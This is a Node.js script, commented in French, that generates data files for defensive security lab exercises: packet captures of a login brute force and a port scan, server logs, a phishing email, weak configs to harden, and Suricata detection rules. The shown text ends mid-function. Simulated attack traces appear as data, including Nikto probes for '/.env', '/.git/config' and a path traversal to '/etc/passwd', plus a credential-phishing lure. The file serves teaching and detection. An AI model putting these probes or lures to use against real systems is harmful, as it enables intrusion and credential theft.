'use strict';
// Génère les fichiers de données téléchargeables des TP dans public/labs/.
// Tout est fictif et défensif : adresses des plages de documentation (RFC 5737), aucune cible réelle.
const fs = require('fs'), path = require('path');
const OUT = path.join(__dirname, '..', '..', 'public', 'labs');
fs.mkdirSync(OUT, { recursive: true });
// Générateur pseudo-aléatoire à graine fixe : les fichiers sont identiques à chaque génération.
let SEED = 20261025;
const rand = () => { SEED |= 0; SEED = SEED + 0x6D2B79F5 | 0; let t = Math.imul(SEED ^ SEED >>> 15, 1 | SEED); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; };

/* ───────── Écriture d'un fichier .pcap (format libpcap classique) ─────────
   Ethernet II + IPv4 + TCP (+ charge utile). Les sommes de contrôle sont à 0 :
   Wireshark affiche la trame normalement (vérification désactivée par défaut). */
const be16 = n => Buffer.from([n >> 8 & 255, n & 255]);
const be32 = n => Buffer.from([n >>> 24 & 255, n >>> 16 & 255, n >>> 8 & 255, n & 255]);
const le16 = n => Buffer.from([n & 255, n >> 8 & 255]);
const le32 = n => Buffer.from([n & 255, n >> 8 & 255, n >> 16 & 255, n >>> 24 & 255]);
const mac = s => Buffer.from(s.split(':').map(h => parseInt(h, 16)));
const ip = s => Buffer.from(s.split('.').map(Number));

function eth(dst, src, payload) { return Buffer.concat([mac(dst), mac(src), be16(0x0800), payload]); }
function ipv4(src, dst, proto, payload) {
  const total = 20 + payload.length;
  // 0x45 version/IHL · DSCP · longueur totale · identification · flags(0x4000=DF) · TTL 0x40 · protocole · somme 0 · src · dst (20 octets)
  const h = Buffer.concat([Buffer.from([0x45, 0x00]), be16(total), be16(1 + (rand() * 0xfffe | 0)), be16(0x4000), Buffer.from([0x40, proto]), be16(0), ip(src), ip(dst)]);
  return Buffer.concat([h, payload]);
}
function tcp(sport, dport, seq, ack, flags, payload = Buffer.alloc(0)) {
  // offset 5 (20 octets), fenêtre 64240
  const h = Buffer.concat([be16(sport), be16(dport), be32(seq), be32(ack), Buffer.from([0x50, flags]), be16(64240), be16(0), be16(0)]);
  return Buffer.concat([h, payload]);
}
const FLAG = { SYN: 0x02, ACK: 0x10, PSH: 0x18, FIN: 0x11, RST: 0x04 };
function writePcap(file, packets) {
  const parts = [Buffer.concat([le32(0xa1b2c3d4), le16(2), le16(4), le32(0), le32(0), le32(65535), le32(1)])]; // en-tête global, link type 1 = Ethernet
  let t = 1_730_000_000;   // base de temps (époque fictive, octobre 2026 approx.)
  for (const p of packets) {
    t += 0.001 + rand() * 0.4;
    const sec = Math.floor(t), usec = Math.floor((t - sec) * 1e6);
    parts.push(Buffer.concat([le32(sec), le32(usec), le32(p.length), le32(p.length)]), p);
  }
  fs.writeFileSync(path.join(OUT, file), Buffer.concat(parts));
}

// TP Wireshark : une série de connexions, dont des tentatives répétées sur /login.php depuis une seule IP.
(() => {
  const CLIENT = 'ca:fe:11:22:33:44', SRV = 'de:ad:be:ef:00:10', ATT = 'ca:fe:99:88:77:66';
  const srvIP = '192.0.2.10', okIP = '198.51.100.9', atkIP = '203.0.113.42';
  const http = s => Buffer.from(s, 'ascii');
  const pkts = [];
  // trafic légitime (TLS simulé par une connexion 443 établie)
  pkts.push(eth(SRV, CLIENT, ipv4(okIP, srvIP, 6, tcp(51530, 443, 1000, 0, FLAG.SYN))));
  pkts.push(eth(CLIENT, SRV, ipv4(srvIP, okIP, 6, tcp(443, 51530, 5000, 1001, FLAG.SYN | FLAG.ACK))));
  pkts.push(eth(SRV, CLIENT, ipv4(okIP, srvIP, 6, tcp(51530, 443, 1001, 5001, FLAG.ACK))));
  // attaque : de nombreuses requêtes POST /login.php avec des mots de passe différents, depuis atkIP
  let seq = 2000;
  const tries = ['Automne2026', 'Password1', 'azerty123', 'admin', 'Soleil2026', 'Intranet!', '123456', 'bonjour'];
  tries.forEach((pw, i) => {
    const sp = 40000 + i;
    pkts.push(eth(SRV, ATT, ipv4(atkIP, srvIP, 6, tcp(sp, 80, seq, 0, FLAG.SYN))));
    pkts.push(eth(ATT, SRV, ipv4(srvIP, atkIP, 6, tcp(80, sp, 9000 + i, seq + 1, FLAG.SYN | FLAG.ACK))));
    const body = `user=admin&password=${pw}`;
    const req = http(`POST /login.php HTTP/1.1\r\nHost: intranet.exemple\r\nUser-Agent: python-requests/2.31\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ${body.length}\r\n\r\n${body}`);
    pkts.push(eth(SRV, ATT, ipv4(atkIP, srvIP, 6, tcp(sp, 80, seq + 1, 9001 + i, FLAG.PSH | FLAG.ACK, req))));
    const resp = http('HTTP/1.1 401 Unauthorized\r\nContent-Length: 13\r\n\r\nLogin refuse.');
    pkts.push(eth(ATT, SRV, ipv4(srvIP, atkIP, 6, tcp(80, sp, 9001 + i, seq + 1 + req.length, FLAG.PSH | FLAG.ACK, resp))));
    seq += 200;
  });
  writePcap('tp-wireshark-intranet.pcap', pkts);
  // export texte (pour qui n'a pas encore installé Wireshark)
  const lines = ['N°;Temps;Source;Destination;Proto;Info'];
  let n = 1, tt = 2.0;
  const push = (s, d, p, info) => lines.push(`${n++};${(tt += 0.3 + rand() * .3).toFixed(3)};${s};${d};${p};${info}`);
  push(okIP, srvIP, 'TCP', '51530 → 443 [SYN]'); push(srvIP, okIP, 'TCP', '443 → 51530 [SYN, ACK]'); push(okIP, srvIP, 'TLSv1.3', 'Client Hello');
  tries.forEach(() => { push(atkIP, srvIP, 'HTTP', 'POST /login.php'); push(srvIP, atkIP, 'HTTP', '401 Unauthorized'); });
  fs.writeFileSync(path.join(OUT, 'tp-wireshark-intranet.csv'), lines.join('\n'));
})();

// TP journaux : journal d'authentification Linux (auth.log) pour analyse défensive.
(() => {
  const L = [];
  const day = 'Mar 14';
  const add = (t, msg) => L.push(`${day} ${t} srv-intranet sshd[${1000 + (rand() * 8000 | 0)}]: ${msg}`);
  add('08:02:11', 'Accepted password for mlefort from 192.0.2.50 port 52110 ssh2');
  // rafale d'échecs depuis une IP
  const times = ['03:41:02', '03:41:33', '03:42:05', '03:42:41', '03:43:12', '03:43:48', '03:44:20', '03:44:59', '03:45:30', '03:46:04', '03:46:52'];
  times.forEach(t => add(t, 'Failed password for admin from 198.51.100.23 port 40522 ssh2'));
  add('03:47:10', 'Accepted password for admin from 198.51.100.23 port 40522 ssh2');
  add('09:15:03', 'Failed password for invalid user test from 192.0.2.61 port 33180 ssh2');
  add('09:15:20', 'Accepted password for jdurand from 192.0.2.61 port 33182 ssh2');
  L.sort();
  fs.writeFileSync(path.join(OUT, 'tp-linux-auth.log'), L.join('\n') + '\n');
})();

// TP CyberChef : une donnée exfiltrée, encodée en plusieurs couches (Base64 puis hexadécimal).
(() => {
  const secret = 'Exfiltration detectee : compte=svc-sauvegarde hote=192.0.2.77 CS{journal_a_surveiller}';
  const hex = Buffer.from(secret, 'utf8').toString('hex');
  const b64 = Buffer.from(hex, 'utf8').toString('base64');
  fs.writeFileSync(path.join(OUT, 'tp-cyberchef-donnee.txt'),
    "Donnée interceptée dans le trafic sortant d'un poste.\nElle a été encodée deux fois pour passer les filtres. Décode-la (sans rien installer : outil CyberChef en ligne, ou la boîte à outils des défis).\n\n" + b64 + '\n');
})();

// TP Packet Tracer : table d'adressage et plan (le .pkt se construit dans le logiciel).
(() => {
  const rows = [
    'Équipement;Interface;Adresse IP;Masque;Passerelle;VLAN',
    'SW-Élèves;VLAN10;10.10.0.2;255.255.255.0;10.10.0.1;10',
    'SW-Personnels;VLAN20;10.20.0.2;255.255.255.0;10.20.0.1;20',
    'Routeur;G0/0.10;10.10.0.1;255.255.255.0;—;10',
    'Routeur;G0/0.20;10.20.0.1;255.255.255.0;—;20',
    'Routeur;G0/1;203.0.113.2;255.255.255.252;203.0.113.1;—',
    'PC-Élève-1;Fa0;10.10.0.11;255.255.255.0;10.10.0.1;10',
    'Poste-Prof;Fa0;10.20.0.21;255.255.255.0;10.20.0.1;20',
    'Serveur-Web;Fa0;192.0.2.10;255.255.255.0;192.0.2.1;DMZ' ];
  fs.writeFileSync(path.join(OUT, 'tp-packettracer-adressage.csv'), rows.join('\n'));
})();

/* ═══════════════ Données des TP ajoutés (trois niveaux) ═══════════════
   Adresses : plages de documentation RFC 5737 (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24),
   réseau de labo VirtualBox (192.168.56.0/24). Domaines : TLD réservés .example / .test (RFC 2606). */
const W = (f, txt) => fs.writeFileSync(path.join(OUT, f), txt.endsWith('\n') ? txt : txt + '\n');
function udp(sport, dport, payload) { return Buffer.concat([be16(sport), be16(dport), be16(8 + payload.length), be16(0), payload]); }
function dnsName(n) { return Buffer.concat([...n.split('.').map(l => Buffer.concat([Buffer.from([l.length]), Buffer.from(l, 'ascii')])), Buffer.from([0])]); }
function dnsQuery(id, name) { return Buffer.concat([be16(id), be16(0x0100), be16(1), be16(0), be16(0), be16(0), dnsName(name), be16(1), be16(1)]); }
function dnsAnswer(id, name, addr, ttl) {
  return Buffer.concat([be16(id), be16(0x8180), be16(1), be16(1), be16(0), be16(0), dnsName(name), be16(1), be16(1),
    be16(0xc00c), be16(1), be16(1), be32(ttl), be16(4), ip(addr)]);
}

// Lycée · Wireshark : une requête DNS puis une page web en HTTP (non chiffrée).
(() => {
  const PC = 'ca:fe:10:20:30:40', BOX = 'de:ad:be:ef:00:01', pc = '192.168.1.24', dns = '192.168.1.1', web = '192.0.2.80';
  const name = 'cdi.lycee.example', P = [];
  P.push(eth(BOX, PC, ipv4(pc, dns, 17, udp(53211, 53, dnsQuery(0x2b1f, name)))));
  P.push(eth(PC, BOX, ipv4(dns, pc, 17, udp(53, 53211, dnsAnswer(0x2b1f, name, web, 300)))));
  P.push(eth(BOX, PC, ipv4(pc, web, 6, tcp(50412, 80, 100, 0, FLAG.SYN))));
  P.push(eth(PC, BOX, ipv4(web, pc, 6, tcp(80, 50412, 700, 101, FLAG.SYN | FLAG.ACK))));
  P.push(eth(BOX, PC, ipv4(pc, web, 6, tcp(50412, 80, 101, 701, FLAG.ACK))));
  const req = Buffer.from(`GET /horaires.html HTTP/1.1\r\nHost: ${name}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0) Firefox/131.0\r\nAccept: text/html\r\n\r\n`, 'ascii');
  P.push(eth(BOX, PC, ipv4(pc, web, 6, tcp(50412, 80, 101, 701, FLAG.PSH | FLAG.ACK, req))));
  const body = '<html><head><title>Horaires du CDI</title></head><body><h1>CDI : lundi-vendredi 8 h - 17 h</h1></body></html>';
  const resp = Buffer.from(`HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: ${body.length}\r\n\r\n${body}`, 'ascii');
  P.push(eth(PC, BOX, ipv4(web, pc, 6, tcp(80, 50412, 701, 101 + req.length, FLAG.PSH | FLAG.ACK, resp))));
  writePcap('tp-l-dns-web.pcap', P);
  W('tp-l-dns-web.csv', ['N°;Temps;Source;Destination;Proto;Info',
    `1;0.000;${pc};${dns};DNS;Standard query 0x2b1f A ${name}`, `2;0.021;${dns};${pc};DNS;Standard query response 0x2b1f A ${name} A ${web}`,
    `3;0.025;${pc};${web};TCP;50412 → 80 [SYN]`, `4;0.041;${web};${pc};TCP;80 → 50412 [SYN, ACK]`, `5;0.042;${pc};${web};TCP;50412 → 80 [ACK]`,
    `6;0.043;${pc};${web};HTTP;GET /horaires.html HTTP/1.1`, `7;0.067;${web};${pc};HTTP;HTTP/1.1 200 OK (text/html)`].join('\n'));
})();

// Lycée · premiers pas sous Debian : transcription d'un terminal.
W('tp-l-linux-terminal.txt', `# Transcription d'un terminal Debian 12 (machine virtuelle du lycée)
eleve@debian:~$ pwd
/home/eleve
eleve@debian:~$ whoami
eleve
eleve@debian:~$ ls -l
total 20
-rw-r--r-- 1 eleve eleve  812 oct. 12 10:04 notes.txt
-rw-rw-rw- 1 eleve eleve   64 oct. 12 10:05 partage.txt
drwxr-xr-x 2 eleve eleve 4096 oct. 12 10:06 photos
-rwxr-xr-x 1 eleve eleve  230 oct. 12 10:07 sauvegarde.sh
-rw------- 1 eleve eleve  128 oct. 12 10:08 secret.txt
eleve@debian:~$ cat sauvegarde.sh
#!/bin/bash
# Copie le dossier photos dans une archive datée
tar -czf "photos-$(date +%F).tar.gz" photos/
eleve@debian:~$ ls -l /etc/shadow
-rw-r----- 1 root shadow 1203 sept. 30 08:12 /etc/shadow
eleve@debian:~$ cat /etc/shadow
cat: /etc/shadow: Permission non accordée
`);

// Lycée · en-têtes d'un courriel d'hameçonnage.
W('tp-l-courriel-suspect.eml', `Return-Path: <noreply@notif-scolarite.test>
Received: from mail.notif-scolarite.test (mail.notif-scolarite.test [203.0.113.45])
        by mx.lycee-jean-moulin.example with ESMTP id 4QzK2m; Thu, 22 Oct 2026 07:12:44 +0200
Authentication-Results: mx.lycee-jean-moulin.example;
        spf=fail (sender IP is 203.0.113.45) smtp.mailfrom=notif-scolarite.test;
        dkim=none; dmarc=fail header.from=lycee-jean-moulin.example
From: "Service Scolarité" <scolarite@lycee-jean-moulin.example>
Reply-To: support.ent@notif-scolarite.test
To: eleves-seconde@lycee-jean-moulin.example
Subject: URGENT : votre compte ENT sera supprimé sous 24 h
Date: Thu, 22 Oct 2026 07:12:40 +0200
Content-Type: text/html; charset=utf-8

<p>Bonjour,</p>
<p>Suite à une mise à jour de sécurité, votre compte ENT sera <b>définitivement supprimé dans 24 heures</b>.</p>
<p>Pour le conserver, confirmez votre identifiant et votre mot de passe :</p>
<p><a href="http://ent-lycee-verification.test/connexion">https://ent.lycee-jean-moulin.example</a></p>
<p>Le service scolarité</p>
`);

// Supérieur · Nmap : inventaire du réseau de labo (sortie normale).
W('tp-nmap-labo.txt', `# Nmap 7.94 scan initiated Sat Oct 24 14:02:10 2026 as: nmap -sV -T4 192.168.56.0/24
# Réseau « host-only » VirtualBox du labo : machines appartenant à l'étudiant, scan autorisé.
Nmap scan report for 192.168.56.1
Host is up (0.00021s latency).
All 1000 scanned ports on 192.168.56.1 are in ignored states.
Not shown: 1000 filtered tcp ports (no-response)

Nmap scan report for debian-web (192.168.56.10)
Host is up (0.00048s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
80/tcp  open  http     nginx 1.22.1
443/tcp open  ssl/http nginx 1.22.1

Nmap scan report for vieux-serveur (192.168.56.20)
Host is up (0.00052s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
23/tcp   open  telnet  Linux telnetd
3306/tcp open  mysql   MySQL 5.7.42

Nmap scan report for poste-windows (192.168.56.30)
Host is up (0.00061s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Oct 24 14:03:41 2026 -- 256 IP addresses (4 hosts up) scanned in 91.32 seconds
`);

// Supérieur · journal d'accès Nginx (trafic normal + un scanner + une attaque par mots de passe).
(() => {
  const L = [], pages = ['/', '/cours', '/connexion', '/css/app.css', '/js/app.js', '/img/logo.svg', '/devoirs', '/bulletin'];
  const ua = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/131.0', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) Safari/605.1.15', 'Mozilla/5.0 (Linux; Android 14) Chrome/130.0 Mobile'];
  const okIPs = ['192.0.2.31', '192.0.2.45', '192.0.2.58', '198.51.100.12', '198.51.100.73'];
  const ts = s => { const d = new Date(Date.UTC(2026, 9, 24, 7, 0, 0) + s * 1000); const p = n => String(n).padStart(2, '0'); return `24/Oct/2026:${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())} +0000`; };
  let t = 0;
  const line = (ipA, m, u, st, size, agent) => L.push({ t, s: `${ipA} - - [${ts(t)}] "${m} ${u} HTTP/1.1" ${st} ${size} "-" "${agent}"` });
  for (let i = 0; i < 60; i++) { t += 7 + (rand() * 20 | 0); line(okIPs[i % 5], 'GET', pages[(i * 3) % pages.length], 200, 500 + (rand() * 9000 | 0), ua[i % 3]); }
  // scanner de vulnérabilités (Nikto) : 18 réponses 404
  const probes = ['/wp-admin/', '/.env', '/phpmyadmin/', '/admin/', '/backup.zip', '/.git/config', '/config.php.bak', '/server-status', '/wp-login.php', '/db.sql', '/old/', '/test.php', '/.htpasswd', '/install.php', '/cgi-bin/', '/debug', '/api/v1/../../etc/passwd', '/console'];
  let t2 = 1800;
  probes.forEach(u => { t2 += 1; L.push({ t: t2, s: `203.0.113.77 - - [${ts(t2)}] "GET ${u} HTTP/1.1" 404 153 "-" "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007431)"` }); });
  L.push({ t: 1795, s: `203.0.113.77 - - [${ts(1795)}] "GET / HTTP/1.1" 200 4120 "-" "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"` });
  // essais de mots de passe sur l'API : 12 réponses 401
  let t3 = 2600;
  for (let i = 0; i < 12; i++) { t3 += 3; L.push({ t: t3, s: `198.51.100.140 - - [${ts(t3)}] "POST /api/login HTTP/1.1" 401 41 "-" "python-requests/2.31.0"` }); }
  L.sort((a, b) => a.t - b.t);
  W('tp-nginx-access.log', L.map(x => x.s).join('\n'));
})();

// Supérieur · dig : enregistrements DNS d'un domaine.
W('tp-dig.txt', `$ dig lycee.example A +noall +answer
lycee.example.          3600    IN      A       192.0.2.80

$ dig lycee.example MX +noall +answer
lycee.example.          3600    IN      MX      10 mx1.lycee.example.
lycee.example.          3600    IN      MX      20 mx2.lycee.example.

$ dig lycee.example TXT +noall +answer
lycee.example.          3600    IN      TXT     "v=spf1 ip4:192.0.2.0/24 include:_spf.messagerie.example -all"

$ dig _dmarc.lycee.example TXT +noall +answer
_dmarc.lycee.example.   3600    IN      TXT     "v=DMARC1; p=quarantine; rua=mailto:dmarc@lycee.example; pct=100"

$ dig lycee.example NS +noall +answer
lycee.example.          86400   IN      NS      ns1.lycee.example.
lycee.example.          86400   IN      NS      ns2.lycee.example.

$ dig www.lycee.example +short
lycee.example.
192.0.2.80
`);

// Supérieur · Wireshark : un scan de ports SYN dans une capture.
(() => {
  const A = 'ca:fe:66:55:44:33', S = 'de:ad:be:ef:00:20', atk = '203.0.113.50', srv = '192.0.2.20';
  const ports = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 3306, 3389, 8080], open = new Set([22, 80, 443]);
  const P = [], rows = ['N°;Temps;Source;Destination;Proto;Info']; let n = 1, tt = 0;
  const row = (s, d, info) => rows.push(`${n++};${(tt += .002).toFixed(3)};${s};${d};TCP;${info}`);
  ports.forEach((p, i) => {
    const sp = 61000 + i;
    P.push(eth(S, A, ipv4(atk, srv, 6, tcp(sp, p, 77000 + i, 0, FLAG.SYN)))); row(atk, srv, `${sp} → ${p} [SYN]`);
    if (open.has(p)) {
      P.push(eth(A, S, ipv4(srv, atk, 6, tcp(p, sp, 5000 + i, 77001 + i, FLAG.SYN | FLAG.ACK)))); row(srv, atk, `${p} → ${sp} [SYN, ACK]`);
      P.push(eth(S, A, ipv4(atk, srv, 6, tcp(sp, p, 77001 + i, 0, FLAG.RST)))); row(atk, srv, `${sp} → ${p} [RST]`);
    } else { P.push(eth(A, S, ipv4(srv, atk, 6, tcp(p, sp, 0, 77001 + i, FLAG.RST | FLAG.ACK)))); row(srv, atk, `${p} → ${sp} [RST, ACK]`); }
  });
  writePcap('tp-wireshark-scan.pcap', P); W('tp-wireshark-scan.csv', rows.join('\n'));
})();

// Supérieur · configuration SSH à durcir.
W('tp-sshd_config', `# /etc/ssh/sshd_config — serveur debian-web (configuration à durcir)
Include /etc/ssh/sshd_config.d/*.conf
Port 22
#ListenAddress 0.0.0.0
PermitRootLogin yes
PubkeyAuthentication yes
PasswordAuthentication yes
PermitEmptyPasswords no
KbdInteractiveAuthentication no
MaxAuthTries 10
LoginGraceTime 2m
X11Forwarding yes
ClientAliveInterval 0
UsePAM yes
PrintMotd no
AcceptEnv LANG LC_*
Subsystem sftp /usr/lib/openssh/sftp-server
`);

// Supérieur · pare-feu nftables et ports en écoute.
W('tp-nft-ruleset.txt', `$ sudo nft list ruleset
table inet filter {
        chain input {
                type filter hook input priority filter; policy accept;
                iif "lo" accept
                ct state established,related accept
                tcp dport { 22, 80, 443, 3306, 8080 } accept
        }

        chain forward {
                type filter hook forward priority filter; policy accept;
        }

        chain output {
                type filter hook output priority filter; policy accept;
        }
}
`);
W('tp-ss-ecoute.txt', `$ sudo ss -tulpn
Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process
udp   UNCONN 0      0            0.0.0.0:68         0.0.0.0:*     users:(("dhclient",pid=512,fd=7))
tcp   LISTEN 0      128          0.0.0.0:22         0.0.0.0:*     users:(("sshd",pid=701,fd=3))
tcp   LISTEN 0      511          0.0.0.0:80         0.0.0.0:*     users:(("nginx",pid=812,fd=6))
tcp   LISTEN 0      511          0.0.0.0:443        0.0.0.0:*     users:(("nginx",pid=812,fd=7))
tcp   LISTEN 0      151          0.0.0.0:3306       0.0.0.0:*     users:(("mariadbd",pid=905,fd=21))
tcp   LISTEN 0      511          0.0.0.0:8080       0.0.0.0:*     users:(("node",pid=1033,fd=19))
`);

// Supérieur · reverse proxy Nginx à corriger.
W('tp-nginx-reverse-proxy.conf', `# /etc/nginx/sites-available/intranet — reverse proxy devant l'application Node.js
server {
    listen 80;
    server_name intranet.lycee.example;
    location / {
        proxy_pass http://127.0.0.1:3000;
    }
}

server {
    listen 443 ssl;
    server_name intranet.lycee.example;
    server_tokens on;

    ssl_certificate     /etc/ssl/intranet/fullchain.pem;
    ssl_certificate_key /etc/ssl/intranet/privkey.pem;
    ssl_protocols TLSv1 TLSv1.2 TLSv1.3;

    location / {
        proxy_pass http://127.0.0.1:3000;
        proxy_set_header Host $host;
    }
}
`);

// Supérieur · certificat TLS (sortie OpenSSL).
W('tp-certificat.txt', `$ openssl x509 -in intranet.crt -noout -text
Certificate:
    Data:
        Version: 3 (0x2)
        Serial Number: 4f:1c:2a:90:7e:33:01:aa
        Signature Algorithm: sha256WithRSAEncryption
        Issuer: C = FR, O = CyberSafe Lab, CN = CyberSafe Lab CA
        Validity
            Not Before: Oct  1 00:00:00 2026 GMT
            Not After : Dec 30 23:59:59 2026 GMT
        Subject: C = FR, O = Lycee Jean Moulin, CN = intranet.lycee.example
        Subject Public Key Info:
            Public Key Algorithm: rsaEncryption
                Public-Key: (2048 bit)
        X509v3 extensions:
            X509v3 Subject Alternative Name:
                DNS:intranet.lycee.example, DNS:www.intranet.lycee.example
            X509v3 Basic Constraints: critical
                CA:FALSE
            X509v3 Extended Key Usage:
                TLS Web Server Authentication

$ openssl s_client -connect intranet.lycee.example:443 -servername intranet.lycee.example </dev/null
...
New, TLSv1.3, Cipher is TLS_AES_256_GCM_SHA384
Server public key is 2048 bit
...
Verify return code: 19 (self-signed certificate in certificate chain)
`);

// Supérieur · Fail2ban : configuration et journal.
W('tp-jail.local', `# /etc/fail2ban/jail.local
[DEFAULT]
bantime  = 3600
findtime = 600
maxretry = 5
ignoreip = 127.0.0.1/8 192.0.2.0/27

[sshd]
enabled = true
port    = ssh

[nginx-http-auth]
enabled = true
port    = http,https
logpath = /var/log/nginx/error.log
`);
W('tp-fail2ban.log', `2026-10-24 02:11:03,412 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 02:11:03
2026-10-24 02:11:19,087 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 02:11:19
2026-10-24 02:11:40,551 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 02:11:40
2026-10-24 02:12:02,903 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 02:12:02
2026-10-24 02:12:21,344 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 02:12:21
2026-10-24 02:12:21,712 fail2ban.actions [612]: NOTICE  [sshd] Ban 198.51.100.23
2026-10-24 03:12:21,800 fail2ban.actions [612]: NOTICE  [sshd] Unban 198.51.100.23
2026-10-24 04:30:10,118 fail2ban.filter  [612]: INFO    [sshd] Found 203.0.113.9 - 2026-10-24 04:30:10
2026-10-24 04:30:14,020 fail2ban.filter  [612]: INFO    [sshd] Found 203.0.113.9 - 2026-10-24 04:30:14
2026-10-24 04:30:18,771 fail2ban.filter  [612]: INFO    [sshd] Found 203.0.113.9 - 2026-10-24 04:30:18
2026-10-24 04:30:22,930 fail2ban.filter  [612]: INFO    [sshd] Found 203.0.113.9 - 2026-10-24 04:30:22
2026-10-24 04:30:27,101 fail2ban.filter  [612]: INFO    [sshd] Found 203.0.113.9 - 2026-10-24 04:30:27
2026-10-24 04:30:27,450 fail2ban.actions [612]: NOTICE  [sshd] Ban 203.0.113.9
2026-10-24 05:02:44,210 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 05:02:44
2026-10-24 05:02:58,640 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 05:02:58
2026-10-24 05:03:11,005 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 05:03:11
2026-10-24 05:03:30,480 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 05:03:30
2026-10-24 05:03:47,912 fail2ban.filter  [612]: INFO    [sshd] Found 198.51.100.23 - 2026-10-24 05:03:47
2026-10-24 05:03:48,233 fail2ban.actions [612]: NOTICE  [sshd] Ban 198.51.100.23
2026-10-24 05:30:27,500 fail2ban.actions [612]: NOTICE  [sshd] Unban 203.0.113.9
2026-10-24 09:41:05,322 fail2ban.filter  [612]: INFO    [nginx-http-auth] Found 203.0.113.140 - 2026-10-24 09:41:05
2026-10-24 09:41:09,870 fail2ban.filter  [612]: INFO    [nginx-http-auth] Found 203.0.113.140 - 2026-10-24 09:41:09
2026-10-24 09:41:12,004 fail2ban.filter  [612]: INFO    [nginx-http-auth] Found 203.0.113.140 - 2026-10-24 09:41:12
2026-10-24 09:41:15,662 fail2ban.filter  [612]: INFO    [nginx-http-auth] Found 203.0.113.140 - 2026-10-24 09:41:15
2026-10-24 09:41:19,011 fail2ban.filter  [612]: INFO    [nginx-http-auth] Found 203.0.113.140 - 2026-10-24 09:41:19
2026-10-24 09:41:19,388 fail2ban.actions [612]: NOTICE  [nginx-http-auth] Ban 203.0.113.140
`);

// Supérieur · rapport Lynis (extrait).
W('tp-lynis-rapport.txt', `$ sudo lynis audit system
[ Lynis 3.0.9 ]
...
  -[ Lynis 3.0.9 Results ]-

  Warnings (2):
  ----------------------------
  ! Root can directly login via SSH [SSH-7412]
      https://cisofy.com/lynis/controls/SSH-7412/
  ! iptables/nftables module(s) loaded, but no rules active [FIRE-4512]
      https://cisofy.com/lynis/controls/FIRE-4512/

  Suggestions (6):
  ----------------------------
  * Install fail2ban to automatically ban hosts that commit multiple authentication errors [DEB-0880]
  * Install unattended-upgrades to apply security updates automatically [PKGS-7420]
  * Configure minimum password age in /etc/login.defs [AUTH-9286]
  * Disable drivers like USB storage when not used, to prevent unauthorized storage or data theft [USB-1000]
  * Consider hardening SSH configuration: MaxAuthTries (set 10 to 3) [SSH-7408]
  * Enable process accounting [ACCT-9622]

  Lynis security scan details:

  Hardening index : 61 [############        ]
  Tests performed : 254
  Plugins enabled : 0
`);

// Supérieur · rapport OWASP ZAP (scan de base de l'application du labo).
W('tp-zap-rapport.txt', `ZAP Scanning Report — scan de base (passif) de http://192.168.56.10 (application du labo)
Généré le 24 oct. 2026

Résumé des alertes
Niveau de risque     Nombre d'alertes
High                 0
Medium               2
Low                  3
Informational        1

Alertes
[Medium] Content Security Policy (CSP) Header Not Set — 6 instances
[Medium] Missing Anti-clickjacking Header — 6 instances
[Low] Cookie without SameSite Attribute — 2 instances (cookie : session)
[Low] Server Leaks Version Information via "Server" HTTP Response Header Field — 9 instances (Server: nginx/1.22.1)
[Low] Strict-Transport-Security Header Not Set — 9 instances
[Informational] Modern Web Application — 1 instance
`);

// Supérieur · Suricata : règles locales et alertes (eve.json).
(() => {
  W('tp-suricata-local.rules', `# /etc/suricata/rules/local.rules — règles de détection du labo
alert tcp any any -> $HOME_NET any (msg:"CYBERSAFE Scan de ports SYN"; flags:S; threshold:type both, track by_src, count 10, seconds 5; classtype:attempted-recon; sid:1000001; rev:1;)
alert http any any -> $HOME_NET any (msg:"CYBERSAFE Tentatives multiples sur /login.php"; flow:to_server; http.method; content:"POST"; http.uri; content:"/login.php"; threshold:type threshold, track by_src, count 3, seconds 60; classtype:attempted-user; sid:1000002; rev:2;)
alert http any any -> $HOME_NET any (msg:"CYBERSAFE User-Agent d'outil de scan (Nikto)"; flow:to_server; http.user_agent; content:"Nikto"; nocase; classtype:web-application-attack; sid:1000003; rev:1;)
`);
  const ev = [], base = Date.UTC(2026, 9, 24, 8, 0, 0);
  const add = (sec, src, dport, sid, msg, sev, proto = 'TCP') => ev.push({ sec, o: { timestamp: new Date(base + sec * 1000).toISOString().replace('Z', '+0000'), event_type: 'alert', src_ip: src, src_port: 40000 + ev.length, dest_ip: '192.0.2.10', dest_port: dport, proto, alert: { action: 'allowed', gid: 1, signature_id: sid, rev: 1, signature: msg, category: sev === 1 ? 'Attempted User Privilege Gain' : sev === 2 ? 'Web Application Attack' : 'Attempted Information Leak', severity: sev } } });
